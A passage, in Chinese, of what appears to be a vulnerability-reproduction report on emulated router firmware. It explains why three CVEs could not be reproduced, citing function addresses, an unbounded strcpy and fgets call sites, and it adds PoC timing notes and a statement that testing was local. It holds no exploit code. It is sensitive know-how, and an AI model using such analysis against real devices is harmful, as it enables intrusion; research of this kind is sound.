| CVE-2023-40846 | 未复现（路径存在但输入不可控） | sub_90998（formWifiBasicSet 调用）读 `/webroot/default.cfg`，`strstr("wl2g.ssid0.ssid")` 后 `strcpy(fp-0x118[0x100], '=' 起)` 无界；但该文件是固件静态文件（最长行 106B，全固件只有读取者、无写入者）→ HTTP 改不到。 |
| CVE-2023-40845 | 未定位入口（本 build 不可达） | sub_34FD0 在函数 0x34a44 内：无 BL/BLX 调用者、无 GOT/重定位项、无字面量引用（同族 0x34980/0x35090 也零引用）→ 死代码/无 HTTP 入口。 |
| CVE-2023-39670 | 未定位（原报告已删） | NVD 只写「via the function fgets」；审了 httpd 全部 44 个 fgets 调用点，长度参数与栈缓冲尺寸均匹配，未发现可触发点；原 GitHub/Wayback 报告 404。 |

> 说明：这 6 条未在 `MANIFEST.json` 登记（MANIFEST 只收三件套齐全的条目；FAIL/UNVERIFIED 需配 POC+报告，本轮未产出可提交的 POC）。

## 已知现象 / 坑

- **warm-up 约 110 s**：容器刚起时 netctrl/multiWAN 还在初始化；此时触发可能丢链。
  PoC 在 `--verify-wait`（默认 150 s）内每 30 s 重发 trigger，会自动等过 warm-up。
- 容器里没有 `strings`（`debian:trixie` + python3-minimal）；看二进制字符串请用宿主。
- 容器内 `/proc` 没挂：`/proc/sys/...` 写入报错（无害）。
- 该固件是 **ARM EABI5 / uClibc**，公开公告写的 "MIPS32 LE" 与实测不符
  （公告的固件 sha256 与本包一致）。

## 安全声明

所有验证都在本机 Docker 容器里对仿真固件进行；抓包为只读被动（dumpcap）；
未改动宿主网络（代理 / 路由 / iptables / 网卡）；实验容器已 `docker rm -f` 清理。
